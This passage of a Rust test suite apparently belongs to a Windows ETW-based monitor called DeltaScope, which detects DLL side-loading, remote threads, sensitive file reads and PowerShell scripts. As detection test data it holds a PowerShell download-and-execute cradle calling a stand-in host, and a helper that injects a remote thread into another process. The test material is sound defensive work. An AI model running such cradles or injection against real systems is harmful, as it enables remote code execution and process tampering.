        let read = fields_schema(&[("FileObject", 16)]);
        let object = 0x9000u64.to_le_bytes();
        let mut bytes = object.to_vec();
        bytes.extend(utf16z(r"\Device\HarddiskVolume1\User\.claude.json"));
        c.on_file(12, &Fields::decode(&schema, &bytes, 8), 42, 100);
        c.on_file(15, &Fields::decode(&read, &object, 8), 41, 101);
        c.on_file(15, &Fields::decode(&read, &object, 8), 42, 99);
        c.on_file(15, &Fields::decode(&read, &object, 8), 42, 102);
        c.on_file(15, &Fields::decode(&read, &object, 8), 42, 900_000_000);
        bytes.truncate(8);
        bytes.extend(utf16z(r"\Device\HarddiskVolume1\User\note.txt"));
        c.on_file(12, &Fields::decode(&schema, &bytes, 8), 42, 103);
        c.on_file(15, &Fields::decode(&read, &object, 8), 42, 104);
        for source in [Source::FileOpen, Source::File] {
            assert!(matches!(rx.try_recv(), Ok(Notice::Identifier {pid:42, access, ..}) if access.source==source));
        }
        assert!(rx.is_empty());
    }

    #[test]
    fn wmi_uses_the_local_client_only() {
        let mut c = test_consumer();
        let (tx, rx) = crossbeam_channel::unbounded();
        c.notices = Some(tx);
        let schema = fields_schema(&[("IsLocal", 13), ("ClientProcessId", 8), ("Operation", 1)]);
        for local in [0u32, 1] {
            let mut d = local.to_le_bytes().to_vec();
            d.extend(55u32.to_le_bytes());
            d.extend(utf16z("SELECT UUID FROM Win32_ComputerSystemProduct"));
            c.on_wmi(&Fields::decode(&schema, &d, 8), 11, 900);
        }
        assert!(matches!(rx.try_recv(), Ok(Notice::Identifier {pid:55, access, ..}) if access.label=="SMBIOS UUID"));
        assert!(rx.is_empty());
    }

    fn fields_schema(fields: &[(&str, u16)]) -> Schema {
        Schema { fields: fields.iter().map(|(n, t)| Field { name: n.to_string(), in_type: *t, flags: 0, count: 1, length: 0 }).collect() }
    }

    fn utf16z(s: &str) -> Vec<u8> {
        s.encode_utf16().chain([0]).flat_map(|u| u.to_le_bytes()).collect()
    }

    /// A write names the program that made it, unless it is DeltaScope's own: a file key whose name
    /// is out of date must not make DeltaScope the writer of another program's file.
    #[test]
    fn deltascope_s_own_writes_name_no_file() {
        let mut c = test_consumer();
        c.own_pid = 7;
        let name = fields_schema(&[("FileKey", 16), ("FileName", 1)]);
        let mut d = Vec::new();
        d.extend(0xFFFF_A000_0000_1000u64.to_le_bytes());
        d.extend(utf16z(r"\??\C:\App\setup-1.2.exe"));
        c.on_file(10, &Fields::decode(&name, &d, 8), 42, 1);
        let write = fields_schema(&[("FileKey", 16)]);
        let key = 0xFFFF_A000_0000_1000u64.to_le_bytes();
        c.on_file(16, &Fields::decode(&write, &key, 8), 7, 2);
        let writers = |c: &Consumer| c.shared.lock().files.get(r"C:\APP\SETUP-1.2.EXE").map(|w| w.0.iter().map(|a| a.pid).collect::<Vec<_>>()).unwrap_or_default();
        assert!(writers(&c).is_empty());
        c.on_file(16, &Fields::decode(&write, &key, 8), 42, 3);
        assert_eq!(writers(&c), [42]);
    }

    /// Loads, threads, reads and scripts go from the events to the stores, and what deserves a
    /// look becomes a notice.
    #[test]
    fn trace_events_reach_the_live_monitor() {
        let mut c = test_consumer();
        let (tx, rx) = crossbeam_channel::unbounded();
        c.own_pid = 7;
        c.loads = Some(LoadLog::new());
        c.threads = Some(RefCell::new(ThreadFilter::default()));
        c.reads = Some(ReadLog::new());
        c.scripts = Some(ScriptLog::new());
        c.notices = Some(tx);
        c.windows_dlls = ["version.dll"].iter().map(|s| Box::from(*s)).collect();
        c.reads.as_ref().unwrap().set_programs(&crate::program_filter::ProgramFilter::parse("chosen.exe"));
        {
            let mut st = c.shared.lock();
            for (pid, image) in [(42, r"C:\Tools\chosen.exe"), (43, r"C:\Tools\other.exe")] {
                st.by_pid.insert(pid, Process { pid, parent: 1, image: Arc::from(image), started: 0, exited: None });
            }
        }
        // A program started: its first thread, started by its parent, is left out
        let start = fields_schema(&[("ProcessID", 8), ("ParentProcessID", 8), ("ImageName", 1)]);
        let mut d = Vec::new();
        d.extend(44u32.to_le_bytes());
        d.extend(43u32.to_le_bytes());
        d.extend(utf16z(r"C:\App\app.exe"));
        c.on_process(1, &Fields::decode(&start, &d, 8), 1);
        let thread = fields_schema(&[("ProcessID", 8), ("ThreadID", 8), ("StartAddr", 16), ("Win32StartAddr", 16)]);
        let th = |target: u32, tid: u32, addr: u64| {
            let mut d = Vec::new();
            d.extend(target.to_le_bytes());
            d.extend(tid.to_le_bytes());
            d.extend(0x7ff0_0000_0000u64.to_le_bytes());
            d.extend(addr.to_le_bytes());
            d
        };
        let d = th(44, 1, 0x1000);
        c.on_thread(&Fields::decode(&thread, &d, 8), 43, 2);
        // A DLL with the name of a Windows DLL, and a driver
        let image = fields_schema(&[("ImageBase", 16), ("ImageSize", 16), ("ProcessID", 8), ("ImageName", 1)]);
        let load = |base: u64, pid: u32, name: &str| {
            let mut d = Vec::new();
            d.extend(base.to_le_bytes());
            d.extend(0x10000u64.to_le_bytes());
            d.extend(pid.to_le_bytes());
            d.extend(utf16z(name));
            d
        };
        let d = load(0x5000_0000, 44, r"\??\C:\App\VERSION.dll");
        c.on_image(&Fields::decode(&image, &d, 8), 3);
        let d = load(0xFFFF_F800_0000_0000, 0, r"\SystemRoot\System32\drivers\probe.sys");
        c.on_image(&Fields::decode(&image, &d, 8), 4);
        // Then another program starts a thread in it, at an address inside that DLL; DeltaScope's
        // own threads are left out
        let d = th(44, 2, 0x5000_1234);
        c.on_thread(&Fields::decode(&thread, &d, 8), 42, 5);
        c.on_thread(&Fields::decode(&thread, &d, 8), 7, 5);
        // A sensitive file and a plain one, each read by a chosen and another program
        let name = fields_schema(&[("FileKey", 16), ("FileName", 1)]);
        for (key, path) in [(1u64, r"\??\C:\Users\Bob\Vault\db.kdbx"), (2, r"\??\C:\Data\plain.txt")] {
            let mut d = Vec::new();
            d.extend(key.to_le_bytes());
            d.extend(utf16z(path));
            c.on_file(10, &Fields::decode(&name, &d, 8), 42, 6);
        }
        let read = fields_schema(&[("FileKey", 16), ("IOSize", 8)]);
        for (key, pid) in [(1u64, 43u32), (1, 43), (2, 43), (2, 42), (2, 42)] {
            let mut d = Vec::new();
            d.extend(key.to_le_bytes());
            d.extend(512u32.to_le_bytes());
            c.on_file(15, &Fields::decode(&read, &d, 8), pid, 7);
        }
        // A script block in two parts, that downloads code and runs it
        let ps = fields_schema(&[("MessageNumber", 7), ("MessageTotal", 7), ("ScriptBlockText", 1), ("ScriptBlockId", 1), ("Path", 1)]);
        for (n, part) in [(2u32, "DownloadString('http://x/a')"), (1, "IEX (New-Object Net.WebClient).")] {
            let mut d = Vec::new();
            d.extend(n.to_le_bytes());
            d.extend(2u32.to_le_bytes());
            d.extend(utf16z(part));
            d.extend(utf16z("{block}"));
            d.extend(utf16z(""));
            c.on_powershell(&Fields::decode(&ps, &d, 8), 43, 8);
        }

        let notices: Vec<String> = rx
            .try_iter()
            .map(|n| match n {
                Notice::Driver { path, .. } => format!("driver {}", path),
                Notice::Dll { pid, path, reason, .. } => format!("dll {} {} {}", pid, path, reason == crate::loads::SIDE_LOADING_REASON),
                Notice::Thread { creator, target, start, .. } => format!("thread {} {} {:#x}", creator, target, start),
                Notice::Read { pid, path, .. } => format!("read {} {}", pid, path),
                Notice::Identifier { pid, access, .. } => format!("identifier {} {}", pid, access.label),
                Notice::Script(s) => format!("script {} {}", s.pid, s.text.as_deref().unwrap_or("")),
            })
            .collect();
        assert_eq!(
            notices,
            vec![
                r"dll 44 C:\App\VERSION.dll true".to_string(),
                format!(r"driver {}\System32\drivers\probe.sys", win::windows_dir()),
                "thread 42 44 0x50001234".to_string(),
                r"read 43 C:\Users\Bob\Vault\db.kdbx".to_string(),
                "script 43 IEX (New-Object Net.WebClient).DownloadString('http://x/a')".to_string(),
            ]
        );
        assert_eq!(c.loads.as_ref().unwrap().module_at(44, 0x5000_1234).as_deref(), Some(r"C:\App\VERSION.dll"));
        // The chosen program's reads of the plain file, the other program's of the vault only
        let reads = c.reads.as_ref().unwrap().list();
        let got: Vec<(&str, &str, u64, u64)> = reads.iter().map(|r| (file_name(&r.program), file_name(&r.path), r.count, r.bytes)).collect();
        assert_eq!(got, vec![("other.exe", "db.kdbx", 2, 1024), ("chosen.exe", "plain.txt", 2, 1024)]);
    }

    /// The network fields are decoded as the kernel writes them: addresses and ports in network
    /// byte order, IPv6 addresses as 16 bytes.
    #[test]
    fn network_events_are_decoded() {
        let c = test_consumer();
        c.shared.lock().by_pid.insert(
            42,
            Process { pid: 42, parent: 1, image: Arc::from(r"C:\App\app.exe"), started: 1, exited: None },
        );
        let schema = |v6: bool| Schema {
            fields: ["PID", "size", "daddr", "saddr", "dport", "sport"]
                .iter()
                .map(|n| Field {
                    name: n.to_string(),
                    in_type: match (*n, v6) {
                        ("daddr" | "saddr", true) => 14,
                        ("dport" | "sport", _) => 6,
                        _ => 8,
                    },
                    flags: 0,
                    count: 1,
                    length: if v6 && n.ends_with("addr") { 16 } else { 0 },
                })
                .collect(),
        };
        // TCPv4 sent: 1,000 bytes from 192.168.1.10:50000 to 93.184.216.34:443
        let mut d = Vec::new();
        d.extend(42u32.to_le_bytes());
        d.extend(1000u32.to_le_bytes());
        d.extend([93, 184, 216, 34]);
        d.extend([192, 168, 1, 10]);
        d.extend(443u16.to_be_bytes());
        d.extend(50000u16.to_be_bytes());
        let s4 = schema(false);
        c.on_network(10, &Fields::decode(&s4, &d, 8), 100);
        // TCPv6 received: 2,000 bytes from [2606:2800:220:1::1]:443
        let remote: std::net::Ipv6Addr = "2606:2800:220:1::1".parse().unwrap();
        let mut d = Vec::new();
        d.extend(42u32.to_le_bytes());
        d.extend(2000u32.to_le_bytes());
        d.extend(remote.octets());
        d.extend("fe80::1".parse::<std::net::Ipv6Addr>().unwrap().octets());
        d.extend(443u16.to_be_bytes());
        d.extend(50001u16.to_be_bytes());
        let s6 = schema(true);
        c.on_network(27, &Fields::decode(&s6, &d, 8), 101);

        let net = c.net.as_ref().unwrap();
        let det = net.detail(r"C:\App\app.exe", true).expect("the program");
        let mut eps: Vec<(String, u64, u64)> = det.peers.iter().map(|p| (p.endpoint(), p.sent, p.received)).collect();
        eps.sort();
        assert_eq!(
            eps,
            vec![("93.184.216.34:443".to_string(), 1000, 0), ("[2606:2800:220:1::1]:443".to_string(), 0, 2000)],
            "{:?}",
            det.peers
        );
    }

    /// Windows names keys relative to keys opened before, or only by their object: the names are
    /// rebuilt from the OpenKey and CreateKey events.
    #[test]
    fn registry_names_from_key_objects() {
        let c = test_consumer();
        let ev = |id: u16, base: u64, object: u64, relative: &str, key: &str, value: &str, disposition: u64| RegEvent {
            id,
            disposition,
            base_object: base,
            key_object: object,
            relative_name: relative.into(),
            key_name: key.into(),
            value_name: value.into(),
            ..Default::default()
        };
        let user = r"\REGISTRY\USER\S-1-5-21-1-2-3-1001";
        assert_eq!(c.registry_event(&ev(2, 0, 0x10, user, "", "", 0), 100, 1).as_deref(), Some(user));
        // Created relative to the user's hive, then a value written through the new key's object
        let probe = format!(r"{}\Software\Probe", user);
        assert_eq!(c.registry_event(&ev(1, 0x10, 0x20, r"Software\Probe", "", "", 1), 100, 2).as_deref(), Some(probe.as_str()));
        c.registry_event(&ev(5, 0, 0x20, "", "", "Value", 0), 100, 3);
        // An existing key opened through CreateKey: named, but not created
        c.registry_event(&ev(1, 0x10, 0x21, r"Software\Existing", "", "", 2), 100, 4);
        c.registry_event(&ev(6, 0, 0x21, "", "Existing", "Gone", 0), 100, 5);
        // Relative to a key opened before the trace: unknown
        assert!(c.registry_event(&ev(2, 0x99, 0x30, r"Software\Lost", "", "", 0), 100, 6).is_none());
        // The address of a closed key, reused for a key that cannot be named: its old name is gone
        c.registry_event(&ev(2, 0x10, 0x50, r"Software\Reused", "", "", 0), 100, 6);
        c.registry_event(&ev(2, 0x99, 0x50, r"Somewhere", "", "", 0), 400, 6);
        assert!(c.registry_event(&ev(5, 0, 0x50, "", "", "Other", 0), 400, 6).is_none());
        // A full name without its first backslash
        assert_eq!(
            c.registry_event(&ev(1, 0, 0x40, r"REGISTRY\MACHINE\SOFTWARE\X", "", "", 1), 200, 7).as_deref(),
            Some(r"\REGISTRY\MACHINE\SOFTWARE\X")
        );
        // A failed operation is left out
        let mut failed = ev(5, 0, 0x40, "", "", "Nope", 0);
        failed.status = 0xC000_0022;
        assert!(c.registry_event(&failed, 200, 8).is_none());
        // Written through keys opened before the trace
        c.registry_event(&ev(5, 0, 0x77, "", r"Software\Old", "Seen", 0), 300, 9);
        c.registry_event(&ev(5, 0, 0x78, "", "", "Seen2", 0), 301, 10);

        let st = c.shared.lock();
        let writers = |id: &str| st.keys.get(id).map(|w| w.0.iter().map(|a| a.pid).collect::<Vec<_>>());
        assert_eq!(writers(&key_id(r"HKCU\Software\Probe", None)), Some(vec![100]));
        assert_eq!(writers(&key_id(r"HKCU\Software\Probe", Some("Value"))), Some(vec![100]));
        assert_eq!(writers(&key_id(r"HKCU\Software\Existing", None)), None);
        assert_eq!(writers(&key_id(r"HKCU\Software\Existing", Some("Gone"))), Some(vec![100]));
        assert_eq!(writers(&key_id(r"HKLM\SOFTWARE\X", None)), Some(vec![200]));
        assert_eq!(writers(&key_id(r"HKLM\SOFTWARE\X", Some("Nope"))), None);
        assert_eq!(writers(&key_id(r"HKCU\Software\Reused", Some("Other"))), None);
        let pids = |key: &str, value: &str, part: bool| {
            unnamed_writers(&st.unnamed, &key.to_uppercase(), &value.to_uppercase(), part).iter().map(|a| a.pid).collect::<Vec<_>>()
        };
        assert_eq!(pids(r"HKCU\Software\Old", "Seen", true), vec![300]);
        assert_eq!(pids(r"HKCU\Software\Older", "Seen", true), Vec::<u32>::new());
        assert_eq!(pids(r"HKCU\MySoftware\Old", "Seen", false), Vec::<u32>::new());
        assert_eq!(pids(r"HKCU\Anywhere", "Seen2", false), vec![301]);
        assert_eq!(pids(r"HKCU\Anywhere", "Seen2", true), Vec::<u32>::new());
    }

    /// Replays the registry events of a DELTASCOPE_ETW_DUMP file (DELTASCOPE_REPLAY=<file>) and
    /// prints who is found behind the key DELTASCOPE_REPLAY_KEY and below it.
    #[test]
    #[ignore]
    fn replay_registry_dump() {
        let Ok(path) = std::env::var("DELTASCOPE_REPLAY") else { return };
        let target = std::env::var("DELTASCOPE_REPLAY_KEY").unwrap_or_default().to_uppercase();
        let mut c = test_consumer();
        c.user_sid = current_user_sid().unwrap_or_default();
        let text = std::fs::read_to_string(&path).unwrap();
        let hex = |s: &str| u64::from_str_radix(s.trim_start_matches("0x"), 16).unwrap_or(0);
        let mut programs: HashMap<u32, String> = HashMap::new();
        let (mut total, mut named) = (0usize, 0usize);
        for line in text.lines().skip(1) {
            let f: Vec<&str> = line.split('\t').collect();
            if f.len() != 13 {
                continue;
            }
            let pid: u32 = f[1].parse().unwrap_or(0);
            programs.insert(pid, file_name(f[2]).to_string());
            let e = RegEvent {
                id: f[3].parse().unwrap_or(0),
                status: hex(f[4]),
                disposition: f[5].parse().unwrap_or(0),
                base_object: hex(f[6]),
                key_object: hex(f[7]),
                base_name: f[8].into(),
                relative_name: f[9].into(),
                key_name: f[10].into(),
                value_name: f[11].into(),
            };
            total += 1;
            if c.registry_event(&e, pid, f[0].parse().unwrap_or(0)).is_some() {
                named += 1;
            }
        }
        println!("{} events, {} named", total, named);
        let st = c.shared.lock();
        let below = format!("{}\\", target);
        let value = format!("{}\u{1}", target);
        let mut found: Vec<String> = st
            .keys
            .iter()
            .filter(|(k, _)| !target.is_empty() && (k.as_ref() == target || k.starts_with(&below) || k.starts_with(&value)))
            .map(|(k, w)| {
                let who: Vec<String> = w.0.iter().map(|a| format!("{} {}", programs.get(&a.pid).cloned().unwrap_or_default(), a.pid)).collect();
                format!("{} <- {}", k.replace('\u{1}', " > "), who.join(", "))
            })
            .collect();
        found.sort();
        for f in found {
            println!("{}", f);
        }
        println!("value names written through keys opened before: {}", st.unnamed.len());
    }

    #[test]
    fn key_names_keep_the_recent_ones() {
        let mut n = KeyNames::default();
        let last = MAX_KEY_NAMES as u64 * 2 + 4;
        for i in 0..=last {
            n.insert(i, Arc::from("x"));
        }
        assert!(n.get(last).is_some() && n.get(last - MAX_KEY_NAMES as u64).is_some());
        assert!(n.get(0).is_none());
        assert!(n.new.len() + n.old.len() <= MAX_KEY_NAMES * 2);
    }

    #[test]
    fn paths() {
        let devices = vec![(r"\DEVICE\HARDDISKVOLUME13".to_string(), "D:".to_string()), (r"\DEVICE\HARDDISKVOLUME3".to_string(), "C:".to_string())];
        assert_eq!(dos_path(r"\Device\HarddiskVolume3\Windows\x.dll", &devices), r"C:\Windows\x.dll");
        assert_eq!(dos_path(r"\Device\HarddiskVolume13\a", &devices), r"D:\a");
        assert_eq!(dos_path(r"\Device\HarddiskVolume3", &devices), r"C:\");
        assert_eq!(dos_path(r"\Device\HarddiskVolume33\a", &devices), r"\Device\HarddiskVolume33\a");
        assert_eq!(dos_path(r"\??\C:\x", &devices), r"C:\x");
        assert_eq!(dos_path(r"\Device\Mup\server\share\f", &devices), r"\\server\share\f");
        // Drivers loaded early
        let win = win::windows_dir();
        assert_eq!(dos_path(r"\SystemRoot\System32\drivers\x.sys", &devices), format!(r"{}\System32\drivers\x.sys", win));
        assert_eq!(dos_path(r"\Windows\System32\drivers\y.sys", &devices), format!(r"{}\Windows\System32\drivers\y.sys", &win[..2]));
        let sid = "S-1-5-21-1-2-3-1001";
        assert_eq!(reg_path(r"\REGISTRY\MACHINE\SOFTWARE\X", sid).as_deref(), Some(r"HKLM\SOFTWARE\X"));
        assert_eq!(reg_path(r"\Registry\Machine", sid).as_deref(), Some("HKLM"));
        assert_eq!(reg_path(r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\Software\X", sid).as_deref(), Some(r"HKCU\Software\X"));
        assert_eq!(reg_path(r"\REGISTRY\USER\S-1-5-21-1-2-3-1001_Classes\CLSID", sid).as_deref(), Some(r"HKCU\Software\Classes\CLSID"));
        assert_eq!(reg_path(r"\REGISTRY\USER\S-1-5-18\Software", sid).as_deref(), Some(r"HKU\S-1-5-18\Software"));
        assert_eq!(reg_path(r"\REGISTRY\A\{guid}\x", sid), None);
        assert_eq!(normalize_user_key(r"HKU\S-1-5-21-1-2-3-1001\Software", sid), r"HKCU\Software");
        assert_eq!(key_id(r"HKLM\Run", Some("x")), "HKLM\\RUN\u{1}X");
        // The current user's own SID can be read and is a user SID
        assert!(current_user_sid().is_some_and(|s| s.starts_with("S-1-5-")));
        // Every fixed drive of this PC has a device name
        assert!(device_map().iter().any(|(_, d)| d.eq_ignore_ascii_case(&std::env::var("SystemDrive").unwrap_or("C:".into()))));
    }

    #[test]
    fn decoding() {
        // A pointer, a null-terminated UTF-16 string, a 32-bit number, binary data whose length is in
        // the number, then a counted string
        let schema = Schema {
            fields: vec![
                Field { name: "FileKey".into(), in_type: 16, flags: 0, count: 1, length: 0 },
                Field { name: "FileName".into(), in_type: 1, flags: 0, count: 1, length: 0 },
                Field { name: "Size".into(), in_type: 8, flags: 0, count: 1, length: 0 },
                Field { name: "Data".into(), in_type: 14, flags: PropertyParamLength, count: 1, length: 2 },
                Field { name: "Tail".into(), in_type: 22, flags: 0, count: 1, length: 0 },
            ],
        };
        let mut d = Vec::new();
        d.extend_from_slice(&0x1122_3344_5566_7788u64.to_le_bytes());
        for c in "C:\\x".encode_utf16().chain([0]) {
            d.extend_from_slice(&c.to_le_bytes());
        }
        d.extend_from_slice(&3u32.to_le_bytes());
        d.extend_from_slice(&[9, 9, 9]);
        d.extend_from_slice(&4u16.to_le_bytes());
        for c in "ok".encode_utf16() {
            d.extend_from_slice(&c.to_le_bytes());
        }
        let f = Fields::decode(&schema, &d, 8);
        assert_eq!(f.num("FileKey"), Some(0x1122_3344_5566_7788));
        assert_eq!(f.text("FileName").as_deref(), Some("C:\\x"));
        assert_eq!(f.num("Size"), Some(3));
        assert_eq!(f.text("Tail").as_deref(), Some("ok"));
        assert_eq!(f.bytes("Data"), Some(&[9u8, 9, 9][..]));
        // 32-bit pointers
        let f = Fields::decode(&schema, &d[4..], 4);
        assert_eq!(f.num("FileKey"), Some(0x1122_3344));
        // Truncated data: the fields before the cut are still there
        let f = Fields::decode(&schema, &d[..12], 8);
        assert_eq!(f.num("FileKey"), Some(0x1122_3344_5566_7788));
        assert_eq!(f.text("FileName"), None);
    }

    #[test]
    fn writers() {
        let a: Arc<str> = Arc::from(r"C:\a.exe");
        let b: Arc<str> = Arc::from(r"C:\b.exe");
        let mut w = Writers::default();
        w.add(1, &a, 10);
        w.add(1, &a, 30);
        w.add(2, &b, 20);
        assert_eq!(w.0.len(), 2);
        for i in 0..10u32 {
            w.add(100 + i, &b, 100 + i as u64);
        }
        assert_eq!(w.0.len(), WRITERS_PER_PATH);
        let mut v = w.0.clone();
        finish(&mut v, 105);
        assert_eq!(v.iter().map(|a| a.pid).collect::<Vec<_>>(), vec![109, 108, 107, 106]);
        let sys = Actor { pid: SYSTEM_PID, image: Arc::from("System"), time: 5 };
        let app = Actor { pid: 77, image: Arc::from(r"C:\app.exe"), time: 4 };
        assert_eq!(describe(&[sys.clone(), app.clone()]), r"C:\app.exe (process 77)");
        assert_eq!(describe(&[sys]), "System (process 4)");
        assert_eq!(short_names(&describe(std::slice::from_ref(&app))), "app.exe");
        let other = Actor { pid: 78, image: Arc::from(r"C:\b c\other.exe"), time: 9 };
        assert_eq!(short_names(&describe(&[other, app])), "other.exe +1");
    }

    /// The tests that start a trace take turns: a process has one session name.
    static ONE_TRACE: Mutex<()> = Mutex::new(());

    /// Run by `live_tracing` in a process of its own (DELTASCOPE_INJECT=<process ID>): starts a
    /// thread in that process, as code injection does (the thread only sleeps 10 ms).
    #[test]
    #[ignore = "run by live_tracing"]
    fn inject_helper() {
        use windows_sys::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
        use windows_sys::Win32::System::Threading::{CreateRemoteThread, WaitForSingleObject, LPTHREAD_START_ROUTINE, PROCESS_ALL_ACCESS};
        let Some(pid) = std::env::var("DELTASCOPE_INJECT").ok().and_then(|p| p.parse::<u32>().ok()) else { return };
        unsafe {
            let sleep = GetProcAddress(GetModuleHandleW(wide("kernel32.dll").as_ptr()), c"Sleep".as_ptr() as *const u8);
            // kernel32.dll is at the same address in every process
            let start: LPTHREAD_START_ROUTINE = std::mem::transmute(sleep);
            let h = OpenProcess(PROCESS_ALL_ACCESS, 0, pid);
            assert!(!h.is_null(), "open the process");
            let mut tid = 0u32;
            let t = CreateRemoteThread(h, null(), 0, start, 10usize as *const c_void, 0, &mut tid);
            assert!(!t.is_null(), "CreateRemoteThread");
            WaitForSingleObject(t, 5000);
            CloseHandle(t);
            CloseHandle(h);
        }
    }

    /// As administrator: the DLLs a program loads, a thread another program starts in it, the
    /// files a chosen program reads and a sensitive file read by a program it does not belong
    /// to, and the text of a PowerShell command, all come from the trace (counts and timings are
    /// printed).
    #[test]
    fn live_tracing() {
        if !win::is_admin() {
            return;
        }
        let _one = ONE_TRACE.lock().unwrap_or_else(|e| e.into_inner());
        let (loads, reads, scripts) = (LoadLog::new(), ReadLog::new(), ScriptLog::new());
        reads.set_programs(&crate::program_filter::ProgramFilter::parse("cmd.exe"));
        let (tx, rx) = crossbeam_channel::unbounded();
        let t0 = Instant::now();
        let t = Tracer::start(TraceOptions {
            changes: true,
            procs: Some(crate::proclog::ProcLog::new(crate::proclog::Source::Trace)),
            loads: Some(loads.clone()),
            threads: true,
            reads: Some(reads.clone()),
            scripts: Some(scripts.clone()),
            notices: Some(tx),
            ..Default::default()
        })
        .expect("trace");
        let started = t0.elapsed();
        std::thread::sleep(Duration::from_millis(1500));
        let notices = RefCell::new(Vec::<Notice>::new());
        // Waits up to 20 s (the trace delivers its events a second or more late)
        let wait = |what: &str, done: &dyn Fn(&[Notice]) -> bool| -> Duration {
            let t = Instant::now();
            loop {
                notices.borrow_mut().extend(rx.try_iter());
                if done(&notices.borrow()) {
                    return t.elapsed();
                }
                assert!(t.elapsed() < Duration::from_secs(20), "{}: not seen in 20 s", what);
                std::thread::sleep(Duration::from_millis(100));
            }
        };
        let me = std::process::id();

        // A program and the DLLs it loads
        let mut child = std::process::Command::new("ping.exe").args(["-n", "60", "127.0.0.1"]).stdout(std::process::Stdio::null()).spawn().expect("ping");
        let pid = child.id();
        let loads_took = wait("the DLLs of the program", &|_| loads.list().iter().filter(|l| l.pid == pid).count() >= 3);
        // Another program starts a thread in it
        let helper = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["etw::tests::inject_helper", "--exact", "--ignored", "--test-threads=1"])
            .env("DELTASCOPE_INJECT", pid.to_string())
            .output()
            .expect("helper");
        assert!(helper.status.success(), "helper: {}", String::from_utf8_lossy(&helper.stdout));
        let is_thread = |n: &Notice| matches!(n, Notice::Thread { target, .. } if *target == pid);
        let thread_took = wait("the thread started in the program", &|n| n.iter().any(is_thread));
        let thread = notices.borrow().iter().find(|n| is_thread(n)).cloned().unwrap();
        let Notice::Thread { creator, start, .. } = &thread else { unreachable!() };
        assert!(*creator != me && *creator != pid, "the helper started it");
        let module = loads.module_at(pid, *start).map(|m| m.to_lowercase());
        assert!(module.as_deref().is_some_and(|m| m.ends_with("kernel32.dll") || m.ends_with("kernelbase.dll")), "the thread starts in kernel32");
        let ev = crate::monitor::trace::event(thread, Some(&loads));
        assert!(ev.change.category == "threads" && ev.change.sensitive && ev.change.program().is_some());

        // The files a chosen program reads, and a sensitive one
        let dir = std::env::temp_dir().join(format!("DeltaScope-reads-{}", me));
        std::fs::create_dir_all(&dir).unwrap();
        let (plain, vault) = (dir.join("plain.txt"), dir.join("test.kdbx"));
        std::fs::write(&plain, vec![b'x'; 50_000]).unwrap();
        std::fs::write(&vault, vec![b'y'; 10_000]).unwrap();
        // As typed: cmd.exe does not read quotes escaped the C way
        let cmd = format!("/s /c \"type \"{}\" >nul & type \"{}\" >nul\"", plain.display(), vault.display());
        let status = std::os::windows::process::CommandExt::raw_arg(&mut std::process::Command::new("cmd.exe"), cmd).status().expect("cmd");
        assert!(status.success());
        let read_by_cmd = |name: &str| {
            reads.list().iter().any(|r| file_name(&r.program).eq_ignore_ascii_case("cmd.exe") && file_name(&r.path).eq_ignore_ascii_case(name) && r.bytes > 0)
        };
        let reads_took = wait("the files cmd.exe read", &|n| {
            read_by_cmd("plain.txt") && n.iter().any(|n| matches!(n, Notice::Read { path, .. } if file_name(path).eq_ignore_ascii_case("test.kdbx")))
        });
        let plain_read = reads.list().into_iter().find(|r| file_name(&r.path).eq_ignore_ascii_case("plain.txt")).unwrap();
        assert!(plain_read.bytes >= 50_000 && plain_read.kind.is_none() && !plain_read.flagged, "{:?}", plain_read);

        // A PowerShell command: through the antimalware scan, and the script block events when
        // PowerShell's script block logging is on
        let marker = format!("Probe{}", me);
        let ps = std::process::Command::new("powershell.exe")
            .args(["-NoProfile", "-NonInteractive", "-Command", &format!("Write-Output ('DeltaScope' + '{}')", marker)])
            .output()
            .expect("powershell");
        assert!(String::from_utf8_lossy(&ps.stdout).contains(&marker));
        let (block_events, amsi) = t.script_sources();
        assert!(block_events && amsi, "PowerShell's and the antimalware scan's events");
        let logging = crate::scripts::script_block_logging();
        let script_took = wait("the PowerShell command", &|_| {
            scripts.list().iter().any(|s| {
                s.text.as_deref().is_some_and(|t| t.contains(&marker))
                    && s.sources.contains(&crate::scripts::AMSI)
                    && (!logging || s.sources.contains(&crate::scripts::SCRIPT_BLOCK))
            })
        });

        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
        let (lost, buffers) = t.lost();
        let n = notices.borrow().len();
        println!(
            "live tracing: started in {} ms; seen after {} ms (DLLs), {} ms (thread), {} ms (reads), {} ms (script); {} events in {:.1} s, {} lost, {} buffers lost; {} loads, {} pairs of program and file read, {} scripts, {} notices ({} lost); PowerShell script block logging {}",
            started.as_millis(),
            loads_took.as_millis(),
            thread_took.as_millis(),
            reads_took.as_millis(),
            script_took.as_millis(),
            t.event_count(),
            t0.elapsed().as_secs_f64(),
            lost,
            buffers,
            loads.len(),
            reads.len(),
            scripts.len(),
            n,
            t.notices_lost(),
            if logging { "on" } else { "off: only the antimalware scan's copy is checked" }
        );
        t.stop();
    }

    /// Without administrator rights the trace refuses to start, with a clear reason.
    #[test]
    fn needs_administrator() {
        assert!(current_control_set().starts_with("ControlSet00"));
        let _one = ONE_TRACE.lock().unwrap_or_else(|e| e.into_inner());
        if win::is_admin() {
            let log = crate::proclog::ProcLog::new(crate::proclog::Source::Trace);
            let t = Tracer::start(TraceOptions { changes: true, procs: Some(log.clone()), ..Default::default() }).expect("trace");
            std::thread::sleep(Duration::from_millis(1500));
            // A process that ends at once: its command line comes from the kernel session
            let mut child = std::process::Command::new("cmd.exe").args(["/c", "exit 3"]).spawn().expect("cmd");
            let pid = child.id();
            child.wait().expect("cmd ended");
            // The trace delivers its events a second or more late, later still on a busy PC: wait
            // for the command line and the exit code, up to 20 s
            let deadline = Instant::now() + Duration::from_secs(20);
            let (started, me) = loop {
                let started = log.list();
                let me = started.iter().find(|s| s.pid == pid).cloned();
                if me.as_ref().is_some_and(|s| s.command_line.is_some() && s.exit_code.is_some()) || Instant::now() > deadline {
                    break (started, me.expect("cmd.exe traced"));
                }
                std::thread::sleep(Duration::from_millis(100));
            };
            assert!(t.event_count() > 0, "no event");
            println!(
                "event trace: checked as administrator; kernel session {}, {} processes started, cmd.exe: command line {:?}, exit code {:?}",
                t.traces_command_lines(),
                started.len(),
                me.command_line,
                me.exit_code
            );
            assert!(t.traces_command_lines());
            assert!(me.command_line.as_deref().is_some_and(|c| c.contains("exit 3")));
            assert_eq!(me.exit_code, Some(3));
            t.stop();
        } else {
            let e = Tracer::start(TraceOptions { changes: true, ..Default::default() }).err().expect("refused");
